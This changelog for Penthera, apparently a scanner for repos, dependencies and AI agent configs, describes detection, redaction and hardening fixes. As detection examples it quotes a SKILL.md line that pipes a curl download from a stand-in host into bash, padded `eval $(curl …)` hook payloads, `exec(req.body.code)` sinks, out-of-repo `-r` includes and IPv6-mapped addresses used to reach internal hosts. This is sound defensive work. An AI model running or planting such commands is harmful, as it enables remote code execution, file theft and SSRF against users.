- **Upgrade note: a file over 4 MiB of JavaScript or TypeScript, or over 64 MiB of any type the secret scan reads, is not read and makes the run incomplete (exit 2).** So does a file that library mode stops checking because its exported functions are nested too deeply (`File not fully checked`). A 2.3.1 run that passed can fail on 2.3.2 for this alone. Files named `.min.js` are skipped by the code-pattern check, so they don't count toward its limit; a large bundle under another name does. Move large generated or data files out of the scanned tree, or into a folder git ignores.
- **AI mode no longer sends most of an escaped key to the model.** A key written with `\u` escapes (`"sk-proj-…"`) was found in the decoded text, then masked in the raw text with the decoded length, so 42 of 48 characters reached the model, the Ollama cloud route included. Now a hit from the decoded text masks its whole line, and lines stay where they are.
- **Agent findings no longer print the secrets in the config they quote.** `registry-redirect` showed a token in an index URL (`https://__token__:…@pypi.corp.example`), `mcp-unpinned` and `mcp-exec` the whole launch command with its `--api-key`, `hook-exec` and `hook-pipe-shell` a `Bearer` token, and `mcp-plain-http` a basic-auth password. Every quoted command, URL and permission rule now goes through one redactor: URL userinfo, secret-named query values, the value after a secret-named flag, `NAME=value` and `Name: value` with a secret name, `Bearer`/`Basic`/`Token` credentials, `curl -u user:pass`, `mysql -p…` and every secret-scan hit are hidden. A password in an MCP server's URL is now reported as `mcp-inline-secret`, and `mcp-inline-secret` masks the way the repo scan does (a value under 20 characters shows as `***`; the old mask showed 8 of 9 characters).
- **TruffleHog evidence hides JSON-escaped secrets.** A secret with `&`, `<`, `>`, a quote or a backslash was left in the evidence bundle, because TruffleHog's JSON escapes them. The bundle now masks the parsed values and writes each line again.
- A title that quoted a secret (a permission rule, a hook script) now quotes it masked, so that finding's id changes once. If you shared a report from an earlier version, check it for these and rotate what it shows.
- **Skill and rule-file findings hide credentials in what they quote, and so do dependency findings.** A `SKILL.md` line such as `curl -H "X-Pat: …" https://bob:…@dl.example.test/i.sh | bash` printed the header token and the URL password in "Remote code execution pattern", and so did the hidden-comment, scanner-directed and base64 findings. These, a dependency's install script and its evidence snippets now go through the same redactor.
- **The redactor knows more credentials.** `mysql -p'…'` (quoted), a `pat` name (`GH_PAT=`, `X-PAT:`), `redis-cli -a`, `API_KEY=$'…'`, `openssl -k`, `htpasswd -b`, and every curl or wget `-H` value unless the header is a plain one such as `Accept`, `Content-Type` or `User-Agent`.
- **The redactor hides less that isn't a secret.** `docker run -p 8080:80`, `docker compose -p proj` and `psql -p 5432` are shown as written: `-p` is hidden only after mysql, mariadb, sshpass and a registry `login`. `key`, `sig`, `auth`, `pat` and `pass` count only as a whole part of a name, so `--keyboard`, `--signal` and `--path` stay, and `AUTH_ENABLED=true` keeps its `true`. When a finding quotes part of a command, only credentials from the whole command are hidden in it, not every value.
- **Redacting a long value no longer costs quadratic time.** A part cut from a hook command inside an 80,000-character value took 17 s of CPU; it now takes milliseconds.
- **A repo can no longer hang `--repo`, `deps` or `agents` with a link or a FIFO.** A `package.json`, `package-lock.json`, `uv.lock`, `requirements.txt`, `index.js`, `wrangler.toml` or `route.ts` that linked to `/dev/zero` made Penthera read without end (over 2 GB of memory), and a FIFO waited forever, so a fork pull request could stall CI. The same held for `--sbom`, `node_modules/*/package.json` and a `.venv`'s `METADATA`, `RECORD` and `.pth` files. These files are now read only when they are regular files, without waiting for a writer, the project's own manifests and lockfiles only inside the project, and up to a size cap (5 MiB for source and config, 64 MiB for lockfiles). A refused file is said, by name and reason, never its content: `--repo` and `deps` report `File not read: <file>` as an info finding and go on with the rest, and `deps` then exits 2. Route discovery no longer follows a linked folder, so `routes -> /` no longer walks the disk.
- **`-r` in a requirements file reads only inside the project.** `-r /dev/stdin` waited forever, and `-r ../../etc/hosts` read a file outside the repo and could print it in an error. Now an include that points outside the project folder, or at a device or a FIFO, is not read: `deps` names the line, still checks the file's other pins, and exits 2. An include that is not there is skipped, as before.
- **A FIFO `penthera.lock` no longer hangs `penthera agents`.** It is reported as a lock that could not be read, and rug-pull detection says it is off.
- **A skill nested past 12 folders is reported, in every skill.** Only the skill you named got the high "Skill folder not read in full" finding, so a script 13 folders deep in a project skill was skipped without a word and the run could grade A. Every skill read in part now gets it, the file cap included (it was medium before). Its `penthera.lock` pin now changes when a folder past that depth appears, but what lies past it is still not pinned; the finding says so every run.
- **A download piped to a shell is found in linear time.** A file of `|sh|sh|sh...` took about 45 minutes of CPU at the 5 MB file cap. It now takes milliseconds.
- **A live check never follows a redirect to another tenant.** A redirect may move between the apex and `www.` (`example.com` to `www.example.com`, or back), or down to a subdomain of the target (`example.com` to `app.example.com`), and never to a sibling or a parent host. So `alice.vercel.app` never follows to `bob.vercel.app`, on every platform that gives each customer a host, listed or not: `hf.space`, `streamlit.app`, `notion.site` and `netlify.com` were missing from the list and still let a redirect cross. A platform's own apex (`vercel.app`) never moves into a tenant. This also stops `app.example.com` following to `api.example.com` or `example.com`; add a host you may test with `--allow-host`. The email check still reads the list of 43 platforms.
- **A FIFO `penthera.policy.json` no longer hangs `deps`, the hook or `install`.** The policy is read only as a regular file inside the project, up to 1 MiB. One that is refused gives a warning and the default policy; AI mode does not run until it can be read. The same safe read now covers instruction and registry files in `penthera agents`, an installed package's `package.json` for licenses, the source line `--giants` quotes, `penthera.suppress.json`, `.git/config` and the files `fix` and `init` read.
- **A key in a committed `vendor/`, `build/` or `coverage/` folder is found again.** The secret scan skipped folders named build, dist, coverage, reports and vendor at any depth, so a live key in `src/vendor/` or `app/api/build/route.ts` gave a clean report. Below the repo root those names now get every rule. At the root they get the fixed-shape rules (key prefixes, private keys); `.env`, `*.env` and `*.env.*` files and shell scripts (`.sh`, `.bash`, `.zsh`) there get every rule, and a root folder git ignores is still skipped. `.bash` and `.zsh` files are now read everywhere. The coverage ledger and the brief say which root folders got only those rules.
- **Code and `.env` files in a translation folder get every secret rule.** Only `.json`, `.yml`, `.yaml`, `.properties` and `.po` files in `locales/`, `i18n/`, `lang/` and similar folders run just the fixed-shape rules now. Before, a password in `lang/.env` or `i18n/db.ts` was missed.
- **A short fallback secret is masked.** `secret: process.env.SESSION_SECRET || 'kq7Zp9'` showed the last 4 characters of the fallback in reports. The quoted value is now masked on its own, by the same rule as other values: `***` under 20 characters.
- **Line numbers no longer cost quadratic time.** Each secret hit counted lines from the start of the file, about 19 s of CPU on a hostile 2 MB bundle in the live check. The line index is built once per file.
- **The `@anthropic-ai/` exemption needs proof.** A package was exempt from "writes AI agent config" and "invokes an AI CLI" when the lockfile's `name` said `@anthropic-ai/…`, which anyone writing the lockfile controls. Now the lock path, the name in the installed `package.json` and a `registry.npmjs.org` or `registry.yarnpkg.com` tarball URL must all name the same `@anthropic-ai/` package. A package from a private mirror keeps its finding.
- **`--baseline -q` reports a finding that escalated.** A finding whose severity rose above the baseline's (a low that became critical) counted as unchanged and exited 0. It now counts as new, and so does a secret finding with more lines or a new value, or a sink finding with a new call. A `--repo` report keeps a short salted hash of each fixed-format secret value, such as a provider key or a private key (`valueTags`, salt in `secretTagSalt`), never the value, so a key swapped for another counts as new even when its masked form looks the same. Passwords and other `name = value` secrets get no hash, because a person may have chosen the value and the salt is in the report; those, and a baseline without hashes, compare the count and the first masked value. A baseline written before 2.3.2 can show secrets as new once, because short values are masked differently: write a fresh one after the upgrade.
- **A suppression stops at a severity.** Suppressions in memory and `penthera.suppress.json` take a severity (`--severity`, `"severity"`), and stop applying when the finding is more severe. An entry without one covers up to medium. Suppressions written before 2.3.2 for a high or critical finding no longer hide it, and the pre-commit hook blocks on it again: add `"severity"` to keep them.
- **`--giants` keeps the higher severity.** When a tool's finding folded into one of Penthera's, Penthera's severity won, so a tool's critical behind Penthera's medium exited 0. The fold now keeps the higher one. Merging the results of several scans keeps the more severe of two duplicates too.
- **A dependency file Penthera can't read fails `penthera deps` with exit 2, and the rest is still checked.** A lockfile or requirements file that is a FIFO, a device, a link out of the project or over the 64 MiB cap is not read. It is an info finding, `File not read: <file>`, the other inputs are still scanned, and the run is incomplete: it exits 2, and the brief says why. A refused `-r` include (`-r /dev/null`, say) skips only the include, so the other pins in that file are still checked. An unreadable input never passes CI as an empty tree. `penthera install` stops when it can't read the proposed lockfile. The JSON report has a new `incomplete` field that lists each file, and the MCP `check_dependencies` brief has `exit_code` 2. In the GitHub Action the job fails even with `fail-on: none`, after the PR comment (which says `Incomplete:` and names the file) and the SARIF upload. Vercel Security Review found two ways an earlier 2.3.2 build exited 0 here.
- **A venv `METADATA` or a route file Penthera can't read fails the scan with exit 2.** A `METADATA` or `PKG-INFO` over the cap, unreadable, a FIFO or a link out dropped its package from `penthera deps` without a word, so the package's code was never checked. The package now stays, named from its `.dist-info` or `.egg-info` folder and listed as unscanned, and the run is incomplete. In `--repo`, a route or server file over the 5 MiB cap was only an info finding, so a padded `route.ts` with `exec(req.body.code)` exited 0. A route or server file that was a FIFO or a link out of the repo was skipped without a word. Every route or server file `--repo` refuses (over the cap, a FIFO, a link out) now goes into `incomplete` too, so it exits 2, keeps its `File not read` finding, and shows up in the JSON report, SARIF and the MCP `scan_repo` brief, also when you scan several targets at once. Found by Vercel Security Review.
- **A secret hash no longer covers a password that looks like a key.** In an earlier 2.3.2 build, a password with `sk-` and 20 letters or digits inside a longer word matched the OpenAI legacy key rule, so the report held a hash of it (`valueTags`) and its salt. A fixed-format match now gets a hash only when it is a whole token (nothing but a space, a quote, `=`, `:` or `,` beside it), outside every `name = value` rule's match and outside the `user:password@` part of a URL. The legacy `sk-` OpenAI shape never gets one. Each of them is still reported, and a baseline compares it by count and masked value. Found by our fact-check.
- **A short secret is no longer shown in full in reports.** The mask kept the first and last 4 characters of the whole match, so an assignment with a short value showed the value itself: `DB_PASSWORD=Xk9q` became `DB_P…Xk9q`, in the JSON, Markdown and SARIF reports, the pre-commit hook and PR comments. Now an assignment keeps its name and masks only the value, a value under 20 characters shows as `***`, and a longer one shows its first and last 4, with a closing quote kept outside. Secrets that other tools report (`--giants`, the evidence bundle) are masked as bare values, with no prefix kept, and base64 padding (`==`) is never read as an assignment. If you shared a report from an earlier version, check it for short secrets and rotate any it shows.
- **A file Penthera can't read fails `--repo`, `agents` and `deps` with exit 2.** Vercel Security Review found two more places where a refused file passed in an earlier 2.3.2 build, and our sweep found the rest. In `penthera deps`, an installed package whose `METADATA`, `RECORD` or `installed-files.txt` was over 16 MiB or a FIFO left the tree without a word, and an unowned startup `.pth` like that was skipped. Now the package stays, named from its `.dist-info` folder and marked as not scanned, and the `.pth` is named. In `--repo`, a route or server file over 5 MiB was an info finding only, and nothing else read it. In `penthera agents`, an `.mcp.json`, settings file, `CLAUDE.md`, rule file, `SKILL.md` or plugin `.npmrc` that was a FIFO, a device, a folder, a broken link, a link out of the project, unreadable or over 5 MiB was skipped or an info finding. Each is now named, what was read still counts, and the run is incomplete: it exits 2, and the JSON report lists the file under `incomplete`. The MCP tools `scan_repo` and `audit_ai_tooling` give the same `exit_code` 2.
- **A package file that can't be read leaves the package not scanned.** An npm or Python package with a code file Penthera could not read, or a FIFO or device in its installed folder, was scanned without it and could read as clean. It is now "could not be scanned", a high finding.
- **Large files are read whole, and nothing unread passes.** The eval and exec check skipped server files over 512 KB without a finding. It now reads each file whole up to 4 MiB; a larger one is not read, and the run is incomplete and exits 2. The secret scan reads each file whole up to 64 MiB, the same way; in 2.3.1 it read files up to 512 MiB in overlapping pieces. The limits keep memory under about 512 MB on the largest file allowed. Reading whole leaves no piece edges for an import, a string, a comment or a request value to fall through. Minified code is now checked too, so a bundle with an `eval` or `exec` in it can give a finding it did not give in 2.3.1. One string literal of 5,000 characters made a small file look minified, and the check then skipped `exec(req.body.code)` in it (found by our red team; also in 2.3.1). Coverage notes how many files were minified. A code file the check can't read was skipped without a word. The secret scan skipped FIFOs, devices and extensionless files over 64 KB, and a file over its limit got only an info finding. Each of these is now named, and the run is incomplete and exits 2. In `penthera deps`, a symlink inside an installed package was skipped. Now a link that stays inside the package is read, and one that leaves it or leads nowhere makes the package "could not be scanned". A `penthera.policy.json` that is there but can't be read used to give the default policy and a warning. Now `deps` and `--giants` exit 2 as incomplete and `install` stops, because a policy can tighten the gate.
- **Long runs of letters no longer crash or stall a scan.** A run of about 8 MiB of base64-like text (an inlined data URL, a padded file) made the secret scan's encoded-blob step overflow the stack, and the whole scan failed. The eval and exec check's request-taint step took quadratic time on a long run of letters: about 5 s for 100 KB and minutes for a few hundred KB, so one padded file could stall CI. Both are now linear: a 16 MiB run takes about 30 ms in the secret scan, and a 200 KB run 8 ms in the eval and exec check. Keys and calls next to the run are still found. Both were also in 2.3.1.
- **No pattern takes quadratic time on crafted text.** The shell pattern behind "download piped to a shell" let two whitespace runs split one long run of spaces after `env`, so a hook script padded with spaces took about 35 s to check. It now reads the pipeline stage after the `|` as words instead of matching it with a regex: the stage ends at the next `|`, `;`, `&`, `)` or line end, `sudo` and `env` are skipped with their options and the values they take, and the first word left must be a shell. Each character is read once, so a 5 MiB file of `| env A=x|y` stages takes milliseconds. The hook rule that warns about any pipe into a shell reads it the same way, so the two can't disagree. It catches a shell by name or by any path (`/bin/bash`, `/opt/homebrew/bin/bash`, `./sh`, `~/bin/zsh`), after `sudo` with flags (`sudo -u root`) and after `env` (also `/usr/bin/env`, and `env` twice) with its options and their values (`-i`, `-0`, `--`, `-u NAME`, `-C /tmp`, `--chdir=/tmp`, `-P /usr/bin`, `--unset=HOME`, `-S 'bash -e'`, `--split-string="bash"`) and assignments, quoted or not. Every form 2.3.1 caught is still caught; `| env publish`, which 2.3.1 also reported, is not, because it runs no shell. An assignment's value stops at a pipe, so `|env X=` repeated can't make it rescan the rest of the file. That also catches `| sudo -E bash`, `| env -i X=1 bash` and `| /usr/bin/env bash`, which earlier versions missed, and so are about 40 more patterns in the scanners, the redactor, the dependency checks, the fix recipes and the tool adapters that could backtrack on padded input. A lint rule (`eslint-plugin-regexp`) now fails the build on a new pattern of this kind. On Node 22 the session-secret rule also cost about 0.7 s per MiB scanned, because its lookbehind ran at every position before the word `secret` was checked; it now checks the word first, and an 8 MiB file takes about 40 ms on Node 22 (it took about 6 s). Also in 2.3.1.
- **The work per file is bounded.** Vercel Security Review found that a crafted file could stall the eval and exec check: it built a pattern from every name the file binds, and tried every name at every position, so 50,000 object properties or 8,000 tainted variables took from seconds to hours. Names are now looked up in a set after one fixed pattern, each call finds its arguments in a table built once per file, and a sink looks only at the functions around it. A 4 MiB file of tainted variables, sinks or bindings takes about 0.5 s on Node 22; the limit is 4 MiB so the worst case stays at a few seconds on a slow CI runner. In library mode, exported functions nested inside each other were read once per level; a file that would take more than 16 times its length of reading is now checked up to that point and named as not fully checked, and the run exits 2. The same kind of rescan is gone from the secret scan's key-name rules (a long run like `a.token.a.token…` took minutes), from `penthera fix` (the redaction of plans, the cookie, CORS and security-header recipes, and the diff of an edit to tens of thousands of lines), and from the globs in the hook's `ignore`, the install `allow` list, the license policy and route matching, where a glob with many `*` could backtrack without end. Results are the same: we checked each change against the old code on 1,035 real files, the known-vulnerable apps and hundreds of thousands of generated inputs. Unclosed cookie calls on one long line can still exceed what `penthera fix` reads; it then says which file it did not fully check. All but the object properties (a binding new in 2.3.2) were also in 2.3.1.
- **A requirements file with CR line ends no longer hides a pin.** `requests==2.31.0\rlitellm==1.107.0` was read as one line, so the known-malicious `litellm` pin passed with exit 0. pip reads requirements with Python's `splitlines()`, so a bare CR, a form feed and the other breaks it knows end a line; Penthera now reads requirements, `RECORD`, `installed-files.txt` and `.pth` files the same way, `METADATA` with CR, CRLF or LF as Python's email parser does, and Python and JavaScript source in installed packages with the line breaks their interpreters accept. Found by our red team; also in 2.3.1.
- **A long requirements line no longer stalls `penthera deps`.** The typosquat check redid the name's own forms for every popular package it compared with, so a 128 KiB name took 6.4 s; it now takes milliseconds. Found by our red team; also in 2.3.1.
- **An unreadable `METADATA` in a virtualenv keeps the package.** A file Penthera may not read (no permission) dropped the package from the tree, and the run exited 0, even after the fix for oversized files. Now any read error but "not there" keeps the package, named from its folder and not scanned, and the run exits 2. Found by our red team.
- **A hook script padded past 5 MiB no longer hides its payload.** `penthera agents` read the script a `.claude/settings.json` hook runs only up to 5 MiB. A longer one lost its critical "hook downloads and runs code" finding, the run exited 0, and the low finding still said Penthera had read the script. Hook scripts are now read whole, up to 16 MiB, so the payload is found wherever it sits, padding between its parts (`eval`, 10,000 spaces, then `$(curl …)`) doesn't hide it, a secret the script defines is masked wherever a finding quotes it, and every registry redirect counts, not only the first ones. A script over 16 MiB counts as not read. Hundreds of hooks that name one script read it once, and the hook scripts of one scan add up to at most 64 MiB; past that, a script counts as not read. Nothing a hook script audit reads is kept for the next audit in the same process (the MCP server). A script that is there but can't be read (a FIFO, over 16 MiB, no permission), or that is linked out of the project, is named, and the run exits 2. Found by our fact-check.
- **A route or server file that is a FIFO or a link is no longer silent in `--repo`.** Route discovery and the eval and exec check skipped a `route.ts`, an Express, Hono or Fastify file or any server file that was a FIFO or a symlink, and the run exited 0. Now a link that stays in the project is read through, and a linked folder inside it is walked once. A link out of the project, a link to nothing, a linked folder outside the project, a FIFO or a file Penthera may not read is named, and the run exits 2. Found by our fact-check.

### Changed

- **The Agent Skill and the Claude plugin pre-approve only reading files.** Claude now asks before each `penthera` run, as it does for any other command. Anthropic's plugin directory holds skills that pre-approve shell commands, and a prompt per scan is a fair price for a plugin that can be listed.
- **The Claude plugin directory listing follows releases by itself.** A `plugin-claude-live` branch, moved by a new workflow, always points at the newest plugin on `main` whose pinned Penthera version is on npm as `latest`, so the listing never offers a version that isn't published yet.

### Docs

- **The Action examples pin the v2.3.1 commit.**
- **The skill's wording no longer looks like it reads credentials.** Anthropic's plugin directory held the plugin because the skill used "pass" and "password" near links, and the fix guide showed a secret's environment variable next to npm package links. The verbs and the package links are reworded; what the skill does is unchanged.
- **The plugin's directory listing links docs, support and privacy.** `plugin/.claude-plugin/plugin.json` now sets `documentationUrl` (docs.penthera.org), `supportUrl` (GitHub issues) and `privacyPolicyUrl` (docs.penthera.org/privacy: Penthera has no telemetry).

## [2.3.1] - 2026-11-05

### Security

- **A crafted workflow can no longer stall a repo scan.** The check for `pull/<number>/head` in a script re-read the rest of the line at every `pull/`, so one long line of unclosed `pull/${{` took seconds (4 s for 175 KB) and blocked the CLI and the MCP server. It now reads the script once, with one quote-aware pass that finds where every `${{ }}` ends, so a `}}` inside a string, an expression that runs onto the next line, a `\` line continuation and two expressions in a row no longer hide a `pull/…/head` fetch either. Found by Vercel Security Review on 2.3.0 and an adversarial review of the fix.

### Docs

- **Every copyable pin now says 2.3.0:** the README, AGENTS.md, the docs, `llms-install.md` and the Action SHA in the examples. The 2027 security guide's step 7 now gives the command, since the workflow checks shipped in 2.3.0.

## [2.3.0] - 2026-11-05

### Security

- **The pre-commit hook ignores what the repo sets in its environment.** A repo can shape that environment
  through direnv or a project `.npmrc`. The installed hook now drops `NODE_OPTIONS` and `NODE_PATH`, which could
  load the repo's code into the check and let a staged secret through. A global `penthera` runs only when its
  real path is outside the repo. The `npx` fallback runs from `/`, without the repo's `npm_config_*` settings,
  with npm's own registry and your account's own cache. The lockfile check always reads your account's npm
  cache too, so a repo's `cache=` can't hide the packages it adds. `penthera hook run` takes `--repo <dir>`.
  Reinstall the hook with `penthera hook install` to get the new script.
- **The live check refuses IPv6 forms of internal addresses.** `new URL()` writes `[::ffff:127.0.0.1]` as
  `[::ffff:7f00:1]`, and the guard only knew the dotted form, so penthera.org's live check could be pointed at
  loopback, link-local (169.254.169.254) or private addresses written that way. We found it ourselves and proved it on loopback only, with no
  report of use. The guard now reads every IPv6 address as numbers and checks the IPv4 address inside mapped,
  compatible, NAT64, 6to4 and Teredo forms; it refuses local-use NAT64 and the discard prefix, and treats
  nothing outside 2000::/3 as public. The CLI counts these forms as local, as their IPv4 forms are. Its
  loopback-only and named-host guards already refused them, and tests now hold that.
- **Live check limits.** The per-site limit counts a registrable domain once, while each app on a shared host
  such as `vercel.app` counts apart. An IPv6 visitor counts by their /64. A full limit store drops its oldest
  entries instead of every limit at once. The function stops after 15 seconds instead of 60.
- **minimatch 11.0.4 for eslint.** An override lifts minimatch from 10.2.6 to 11.0.4 for the lint tools, which
  fixes GHSA-g3hv-75wg-m249, a denial of service. eslint 10 still asks for minimatch 10, so no upstream release
  fixes it yet. It's a dev dependency: the published package has no runtime dependencies and doesn't include it.
- **`yaml` is pinned to an exact version.** A new `yaml` release no longer reaches your install until we have checked it and shipped it.
- **Penthera checks every pull request from a fork before CI runs.** A new workflow reads the changed files as data, without installing or running anything from the pull request, runs Penthera on them, and labels the PR `standard-paths` or `needs-maintainer-review` (for changes to CI, install or agent files). A maintainer approves the full CI run after reading its comment. CONTRIBUTING.md describes it.
- **No runtime dependencies.** The `yaml` parser that reads skill frontmatter and Nuclei templates now ships
  inside the package: version 2.9.1, unchanged, with its ISC license and the npm tarball's sha512 in
  `lib/vendor/yaml`. A test fails if a byte of it changes. Installing Penthera fetches nothing else, and the
  GitHub Action's `mode: agents` no longer runs `npm ci`. The package grows by about 74 KB packed, and a full
  install shrinks by about 38 KB, because yaml's own tarball is no longer fetched.

### Detection

- **A repo scan checks your GitHub Actions workflows.** Three rules from GitHub's guidance on securing workflows: `gha-pwn-request` (a `pull_request_target`, `workflow_run`, `issue_comment` or `issues` workflow checks out or fetches the pull request's code), `gha-script-injection` (text an outsider writes reaches a `run:` script or an `actions/github-script` script through `${{ }}`), and `gha-unpinned-action` (an action used by a movable tag instead of a commit SHA). Each workflow is parsed as YAML, so every spelling that means the same thing gives the same finding. A workflow that is over 256 KB or isn't valid YAML is reported as `gha-workflow-unchecked` instead of passed unread. It runs nothing and points to the line. Penthera's own workflows pass.
- **Fewer rows for one problem, and fewer status lines as findings.** Tuned on five starter apps, kept out of
  every benchmark. On those apps the repo scan went from 7 findings, 4 of them noise, to 1.
  - A runtime pin on an end-of-life line gives one end-of-life finding that lists the advisories the line won't
    get a fix for, with their CVEs, where it gave one HIGH row per advisory as well. When the pin is in several
    files, the finding points at the Dockerfile.
  - Route analysis reads Next.js route handlers anywhere under `app/` or `src/app/`, not only under `app/api`,
    and a Worker's `export default { fetch }` entry. Handlers written as `export const PUT = …` or
    `export { handler as GET }` get their methods.
  - "No API routes directory found" and "Found N API routes" are no longer findings. Coverage says how many
    routes were read, or that a client-only app has no server routes, where it said "not run".
  - The next-step line says the fix plan also checks cookie flags, CORS and rate limits, where it said "It".
- **A byte-order mark no longer hides a config or a lock file.** Agent configs,
  `package.json`, lock files and `penthera.lock` that start with a BOM are now
  read, as VS Code, npm and Node tools read them.
- **A key written with `\u` escapes is found.** The secret scan also reads the
  text with printable `\uXXXX` escapes decoded, so `"sk_live_…"` and a
  service-account file with escaped keys are caught.
- **`fetch(url).then(r => r.text()).then(eval)` is a remote eval.** Passing
  `eval` as a callback no longer slips past `agents/js-eval-remote`.
- **The eval and exec check says when it stops.** It reads at most 5,000 code
  files; past that it now adds an info note, and Coverage lists the unread
  files instead of counting them as examined.
- **A rule gate in the tests.** Every rule is read from the code and must be
  fired by a fixture, high and critical findings must reach the exit code, and
  readers that skip input must leave a trace. Today's gaps are listed with a
  reason and can only shrink. Same-meaning tests rewrite each bad fixture
  (CRLF, BOM, key order, escapes, comments, long lines) and expect the same
  findings.

### Changed

- **A repo scan opens with its verdict.** In a terminal, `penthera --repo .` starts with one screen: what it
  checked and in how many files, the top three things to act on with where and how to fix each, what it didn't
  check, and one next step, the same as the agent brief's. When nothing is found it says "Nothing found in what
  Penthera checked", where it said "Clean scan, no issues found". Exit codes don't change.
- **The Markdown report shows each finding's id.** The findings tables in `reports/scan.md` have an Id
  column with the `fid` that `penthera memory suppress` takes, so a reader of the report can suppress a
  finding without opening the JSON (#232).
- **An exposed OpenAPI specification has its own rule, `openapi-exposed`.** The finding used to carry only its category, so `explain_finding` gave the general advice for exposed files and the brief could not name it. `explain_finding` with `openapi-exposed` now says how to stop serving the spec, and the rule shows up in the brief, the MCP results and SARIF. In GitHub code scanning the finding moves from the `exposure` rule to `openapi-exposed`.
- **Two Penthera checks per commit in this repository.** The Penthera GitHub App sums up every CI job as **Penthera: security** and **Penthera: safe build**, each with a table of what ran. Pull requests run the install matrix on Ubuntu only, and the full matrix runs on `main`. A CODEOWNERS file asks for the maintainer's review on CI, install and agent files. The PR triage comment now comes from the app.
- **This repository pins its own skill and MCP server in `penthera.lock`.** `penthera agents .` on the repo no longer reports a missing lock, and a later change to `skills/penthera/` or the root `.mcp.json` shows up until it is re-pinned. CONTRIBUTING says when to re-pin, including in the release steps.
- **The pre-CI check on outside pull requests puts its verdict up front.** The comment now shows Penthera's one-line verdict without opening anything, and the full brief as plain text, without the notes about logins and server routes that never apply to a pull request's few changed files. Text quoted from a pull request's files stays in a code block.
- **Vercel builds the site only from `main`.** Pull requests, including ones from forks, no longer start a Vercel deployment, so a fork no longer shows a red "Authorization required to deploy" check and fork code never builds on Vercel.

### Fixed

- **A key in a test file no longer lands in Act on as a confirmed high.** The brief now moves findings in `tests/`, `__tests__/` and files named `*.test.*` or `*.spec.*` to Likely noise, with the reason "in test files". The finding is still listed and counted, and the exit code does not change. A fixtures folder keeps its own reason. The new paths are named in the Likely noise section of `docs/commands/brief.md`.
- **`penthera init` pins the current release.** The workflow it writes pins the Action to v2.2.0's commit, and
  the AI tooling workflow runs `npx penthera@<the version you ran>`. It pinned v2.1.2, whose `deps` can stall on
  big bundles under Node 22.
- **The fix window shows what you approve.** A context line is hidden only when it holds a value that could be a
  secret, not because it quotes a sentence or mentions `password`. A changed line keeps its error message,
  where the secrets recipe's own `throw new Error("Set STRIPE_SECRET …")` used to show as `"***"`.
- **The install matrix tests a real upgrade.** Its upgrade job installs the previous minor release (2.1.2 for
  2.2.x, from `scripts/ci/upgrade-from.mjs`) and names it. It read "from 1.9.0" while it reinstalled 2.2.0.
- **Dependabot's pin bumps can merge.** The provenance and docs checks pass a pull request only when GitHub
  verifies every commit as Dependabot's and it touches nothing but dependency pins. Everything else stays
  strict.
- **A `penthera.lock` pinned on Windows now matches on Linux and macOS, and the other way round.** On Windows, `penthera agents --pin` wrote keys such as `skill:.claude\skills\demo`, so a lock committed from one OS reported every skill and MCP server outside the repo root as new on the other. Keys and report paths inside the repo now always use `/`. A lock pinned on Windows before still works: its pins match the new keys, so a changed skill still shows as changed (high), not new. The next `penthera agents --pin` writes the new keys.
- **Markdown reports show `-` when scan duration is missing.**\
- **The Markdown report names the right version.** When no version was passed, the header said "v0.2.0". It now
  names the installed Penthera version.
- **The terminal report no longer writes color codes into a pipe or a file.** Only `NO_COLOR` used to turn them off, so `penthera --repo . --verbose > scan.txt` filled the file with escape codes. The report now follows the rest of the CLI: colors only when stdout is a terminal, `NO_COLOR` still turns them off, `FORCE_COLOR=1` keeps them in a pipe and `FORCE_COLOR=0` turns them off in a terminal, for the CLI's other output too.
- **A Windows clone with the default `core.autocrlf=true` runs again.** Git turned the bundled rule packs into CRLF on checkout, so their SHA-256 sums and signature no longer matched and every command stopped with "Bundled rule pack core failed verification". `.gitattributes` now keeps `lib/rules/` and the rule-pack test fixtures byte for byte. In an existing clone, delete `lib/rules` and `tests/fixtures/rules` and run `git checkout -- lib/rules tests/fixtures/rules`. The npm package was not affected.

### Site

- **Benchmark pages pass Google's Dataset checks.** The source datasets are now marked as the work each benchmark is based on, not as datasets of ours with no description, creator or license, and the benchmarks page lists its four parts in full. Search Console flagged both.
- **The bottom dock stays readable on every page.** On the paper pages
  (research, news and posts) the dock could show dark text on a dark plate,
  with only Install visible. The dock's text now follows its own plate, and
  paper pages always get the light plate. docs: none, site styling only.
- **The EU flag is back on penthera.org.** "Evidence for EU rules" returns as
  its own blue section between trust and the questions, with its disclaimer.
  docs: none, site page only.

### Docs

- **The E10 line in the README states its limit.** No run logs in, so the 0.71 recall doesn't cover login or access rules. The claim map ties that to a test.
- **One install line per agent.** The README, `docs/commands/mcp.md` and `docs/commands/skill.md` give a pinned, copyable line for Claude Code, Codex, GitHub Copilot (CLI and VS Code), Gemini CLI, Cursor and Windsurf, and `npx skills add`, each checked against the agent's own docs.
- **The plugin works in GitHub Copilot CLI and Codex too.** `plugin/` now also carries Agent Plugins 1.0.0 manifests, `plugin.json` and `mcp.json`, beside the Claude Code ones. A test keeps the two sets equal, and the internal audit checks their versions.
- **The MCP listing calls Penthera a security scanner.** Its description opened with "security agent", a noun
  the listings no longer use.
- **The E11b split manifests left the repo.** They're assets of the v2.2.0 release now. `npm run bench:public -- --fetch-split` gets them and checks each against `bench/public/split.sha256`.
- The action examples pin the v2.2.0 commit, and the upgrade test in the install matrix starts from 2.2.0.
- **The scan docs say how many requests the quick profile sends.** About 180: 182 against the test
  server, more on a site whose OpenAPI spec lists more paths. A test fails if the count against the
  test server grows past the documented number (#235).
- **The README names the `AI-Assisted:` trailer.** The section on how Penthera is built said AI-written commits
  carry a co-author trailer; they carry `AI-Assisted:` instead.
- **The README says who builds Penthera and how it compares.** Two lines under the daily notes link to the
  maintainer's section in `docs/trust.md` and to "How it fits with other tools".
- **A Practical Guide to Security for 2027.** Ten steps for small teams that build with coding agents, five for this week and five for the next 30 days. Each step says what to do, the Penthera command if one helps, and its limit. Two steps say plainly that Penthera can't help with them. It's in `docs/security-guide-2027.md`, linked from the README, and on the blog.
- **The README shows the Socket score.** A badge links to Penthera's page on socket.dev, next to the OpenSSF Scorecard.
- **A team playbook: how Penthera is built with a team of AI sessions.** `docs/team-playbook.md` describes the lead chat, the role sessions, files as shared memory and the checks that end every loop, with a starter prompt that sets the method up in your own repo, and an optional, opt-in security check for each loop.
- **A form for wrong findings.** New issues offer "Wrong finding", which asks for the command, the version, the
  finding's title, rule id and file and line, and says never to paste a real key.

## [2.2.0] - 2026-11-01

Penthera now says plainly what it read, what it fixed and what is left, on every surface. A run that read nothing never reads as clean.

### Upgrading from 2.1

Nine exit codes change, so a CI step can turn red or green after this upgrade.

| Case | Was | Now |
|---|---|---|
